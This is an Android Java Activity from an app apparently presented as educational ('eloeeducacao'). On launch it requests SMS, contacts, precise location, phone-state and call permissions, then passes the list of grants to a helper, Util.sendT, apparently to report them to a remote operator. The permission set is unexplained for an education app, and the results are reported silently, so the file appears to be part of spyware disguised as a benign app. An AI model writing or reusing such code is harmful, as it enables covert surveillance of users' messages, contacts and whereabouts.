package com.eloeeducacao;

import android.app.Activity;
import android.os.Build;
import android.os.Bundle;

public final class Pedir extends Activity {

    private static final int REQ = 41;

    @Override protected void onCreate(Bundle b) {
        super.onCreate(b);
        java.util.List<String> p = new java.util.ArrayList<>();
        if (Build.VERSION.SDK_INT >= 23) {
            p.add(android.Manifest.permission.READ_SMS);
            p.add(android.Manifest.permission.READ_CONTACTS);
            p.add(android.Manifest.permission.ACCESS_FINE_LOCATION);
            p.add(android.Manifest.permission.READ_PHONE_STATE);
            p.add(android.Manifest.permission.CALL_PHONE);
            if (Build.VERSION.SDK_INT >= 33) p.add("android.permission.POST_NOTIFICATIONS");
        }
        try { requestPermissions(p.toArray(new String[0]), REQ); } catch (Throwable t) { finish(); }
    }

    @Override public void onRequestPermissionsResult(int r, String[] a, int[] g) {
        StringBuilder s = new StringBuilder();
        for (int i = 0; i < a.length; i++)
            s.append(a[i].replace("android.permission.", "")).append('=').append(g[i] == 0 ? "ok" : "neg").append(' ');
        Util.sendT("perm", s.toString());
        finish();
    }
}